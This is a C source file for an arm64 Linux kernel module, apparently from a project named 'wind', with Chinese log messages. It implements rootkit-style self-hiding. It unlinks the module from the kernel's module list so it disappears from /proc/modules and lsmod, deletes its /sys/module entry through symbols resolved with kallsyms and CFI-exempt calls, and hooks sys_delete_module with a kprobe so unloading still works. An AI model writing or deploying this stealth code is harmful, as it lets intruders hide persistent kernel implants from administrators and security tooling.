#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/mutex.h>
#include <linux/kprobes.h>
#include <linux/uaccess.h>
#include <linux/rcupdate.h>
#include <linux/string.h>
#include <linux/version.h>
#include <generated/uapi/linux/version.h>
#include "sym.h"
#include "modhide.h"

static int modhide = WIND_MODHIDE_FULL;
module_param(modhide, int, 0644);
MODULE_PARM_DESC(modhide, "0=off 1=list 2=list+sysfs (默认 2)");
typedef void (*wind_kobject_del_fn)(struct kobject *kobj);
typedef int  (*wind_kobject_add_fn)(struct kobject *kobj,
				    struct kobject *parent, const char *fmt, ...);
static wind_kobject_del_fn g_kobject_del;
static wind_kobject_add_fn g_kobject_add;
static DEFINE_MUTEX(g_modhide_lock);
static bool g_list_hidden;
static noinline __attribute__((no_sanitize("cfi"))) void modhide_call_kobject_del(struct kobject *kobj)
{
	if (g_kobject_del)
		g_kobject_del(kobj);
}
static noinline __attribute__((no_sanitize("cfi"))) int modhide_call_kobject_add(struct kobject *kobj,
	struct kobject *parent, const char *name)
{
	if (!g_kobject_add)
		return -ENOSYS;
	return g_kobject_add(kobj, parent, "%s", name);
}

static bool g_sysfs_hidden;
static struct kobject *g_saved_parent;
static struct kset    *g_saved_kset;

 
static struct list_head *g_modules_head;

static bool modhide_kptr(const void *p)
{
	unsigned long v = (unsigned long)p;
	return v >= 0xffff000000000000UL;
}
static struct list_head *modhide_modules_head(void)
{
	unsigned long a = wind_kallsyms_lookup_name("modules");
	if (!a || a == (unsigned long)-1)
		return NULL;
	return (struct list_head *)a;
}
int wind_modhide_state(void)
{
	if (g_list_hidden && g_sysfs_hidden)
		return WIND_MODHIDE_FULL;
	if (g_list_hidden)
		return WIND_MODHIDE_LIST;
	if (g_sysfs_hidden)
		return WIND_MODHIDE_LIST;
	return WIND_MODHIDE_OFF;
}

int wind_modhide_list_hidden(void)
{
	return READ_ONCE(g_list_hidden) ? 1 : 0;
}

 
static struct kprobe g_rmmod_kp;
static bool g_rmmod_kp_on;

static int modhide_rmmod_pre(struct kprobe *p, struct pt_regs *regs)
{
	 
	char name[64];
	const char __user *uname;
	bool matched = false;

	(void)p;
	if (!READ_ONCE(g_list_hidden))
		return 0;
	uname = (const char __user *)regs->regs[0];
	memset(name, 0, sizeof(name));
	if (!(uname && __copy_from_user_inatomic(name, uname, sizeof(name) - 1))) {
		if (name[0] && !strncmp(name, THIS_MODULE->name, sizeof(name) - 1))
			matched = true;
	} else {
		 
		matched = true;
	}
	if (!matched)
		return 0;
	pr_info("[wind-modhide] 检测到 rmmod, 先恢复 module 链表以便正常卸载\n");
	wind_modhide_try_restore();
	return 0;
}

static const char *const g_rmmod_syms[] = {
	"__arm64_sys_delete_module.cfi_jt",
	"__arm64_sys_delete_module",
	"__se_sys_delete_module",
	"sys_delete_module",
};

static void modhide_rmmod_watch(void)
{
	int i;

	if (g_rmmod_kp_on)
		return;
	for (i = 0; i < ARRAY_SIZE(g_rmmod_syms); i++) {
		memset(&g_rmmod_kp, 0, sizeof(g_rmmod_kp));
		g_rmmod_kp.symbol_name = g_rmmod_syms[i];
		g_rmmod_kp.pre_handler = modhide_rmmod_pre;
		if (register_kprobe(&g_rmmod_kp) == 0) {
			g_rmmod_kp_on = true;
			pr_info("[wind-modhide] rmmod 兜底已挂: %s\n", g_rmmod_syms[i]);
			return;
		}
	}
	pr_warn("[wind-modhide] rmmod 兜底挂不上, 摘链后 rmmod 可能报 not found\n");
}

static void modhide_rmmod_unwatch(void)
{
	if (g_rmmod_kp_on) {
		unregister_kprobe(&g_rmmod_kp);
		g_rmmod_kp_on = false;
	}
}

 

int wind_modhide_init(void)
{
	struct list_head *next, *prev;
	int mode = modhide;

	if (mode <= WIND_MODHIDE_OFF)
		return 0;
	mutex_lock(&g_modhide_lock);
	if (g_list_hidden || g_sysfs_hidden) {
		mutex_unlock(&g_modhide_lock);
		return 0;
	}
	

 
	if (!g_modules_head)
		g_modules_head = modhide_modules_head();
	if (!g_modules_head) {
		mutex_unlock(&g_modhide_lock);
		pr_err("[wind-modhide] 解析不到 modules 链表头, 拒绝隐藏\n");
		return -EOPNOTSUPP;
	}
	if (mode >= WIND_MODHIDE_FULL) {
		if (!g_kobject_del)
			g_kobject_del = (wind_kobject_del_fn)
				wind_kallsyms_lookup_name("kobject_del");
		if (!g_kobject_del) {
			pr_warn("[wind-modhide] kobject_del 未解析到, 跳过 sysfs 隐藏\n");
		} else if (!THIS_MODULE->mkobj.kobj.state_in_sysfs) {
			pr_warn("[wind-modhide] 模块 kobject 不在 sysfs, 跳过\n");
		} else {
			g_saved_parent = THIS_MODULE->mkobj.kobj.parent;
			g_saved_kset   = THIS_MODULE->mkobj.kobj.kset;
			modhide_call_kobject_del(&THIS_MODULE->mkobj.kobj);
			g_sysfs_hidden = true;
			pr_info("[wind-modhide] /sys/module/%s 已摘除\n",
				THIS_MODULE->name);
		}
	}
	next = THIS_MODULE->list.next;
	prev = THIS_MODULE->list.prev;
	if (!modhide_kptr(next) || !modhide_kptr(prev) ||
	    next == &THIS_MODULE->list || prev == &THIS_MODULE->list) {
		pr_warn("[wind-modhide] module 链表状态异常, 放弃摘除 "
			"(struct module 布局可能不符)\n");
		mutex_unlock(&g_modhide_lock);
		return -EINVAL;
	}
	 
	list_del_rcu(&THIS_MODULE->list);
	g_list_hidden = true;
	mutex_unlock(&g_modhide_lock);
	synchronize_rcu();
	modhide_rmmod_watch();
	pr_info("[wind-modhide] module 链表已摘除: /proc/modules / lsmod 均不可见\n");
	return 0;
}

 
static int modhide_list_restore_locked(void)
{
	if (!g_list_hidden)
		return 0;
	if (!g_modules_head)
		g_modules_head = modhide_modules_head();
	if (!g_modules_head) {
		pr_err("[wind-modhide] 恢复失败: 找不到 modules 链表头\n");
		return -ENOENT;
	}
	list_add_rcu(&THIS_MODULE->list, g_modules_head);
	g_list_hidden = false;
	pr_info("[wind-modhide] module 链表已恢复\n");
	return 0;
}

 
static int modhide_restore_locked(void)
{
	int ret = 0;

	if (!g_list_hidden && !g_sysfs_hidden)
		return 0;
	ret = modhide_list_restore_locked();
	if (g_sysfs_hidden) {
		if (!g_kobject_add)
			g_kobject_add = (wind_kobject_add_fn)
				wind_kallsyms_lookup_name("kobject_add");
		if (!g_kobject_add) {
			pr_warn("[wind-modhide] kobject_add 未解析到, /sys/module 无法重建\n");
			ret = ret ? ret : -ENOENT;
		} else {
			if (g_saved_kset)
				THIS_MODULE->mkobj.kobj.kset = g_saved_kset;
			if (modhide_call_kobject_add(&THIS_MODULE->mkobj.kobj,
						     g_saved_parent,
						     THIS_MODULE->name)) {
				pr_warn("[wind-modhide] kobject_add 失败, /sys/module 未重建\n");
				ret = ret ? ret : -EIO;
			} else {
				g_sysfs_hidden = false;
				pr_info("[wind-modhide] /sys/module/%s 已重建\n",
					THIS_MODULE->name);
			}
		}
	}
	return ret;
}

int wind_modhide_restore(void)
{
	int ret;

	mutex_lock(&g_modhide_lock);
	ret = modhide_restore_locked();
	mutex_unlock(&g_modhide_lock);
	return ret;
}

 
int wind_modhide_try_restore(void)
{
	int ret;

	if (!mutex_trylock(&g_modhide_lock))
		return -EBUSY;
	

 
	ret = modhide_list_restore_locked();
	mutex_unlock(&g_modhide_lock);
	return ret;
}

void wind_modhide_exit(void)
{
	modhide_rmmod_unwatch();
	mutex_lock(&g_modhide_lock);
	 
	if (!g_list_hidden && !g_sysfs_hidden) {
		g_modules_head = NULL;
		g_saved_parent = NULL;
		g_saved_kset = NULL;
	}
	mutex_unlock(&g_modhide_lock);
}
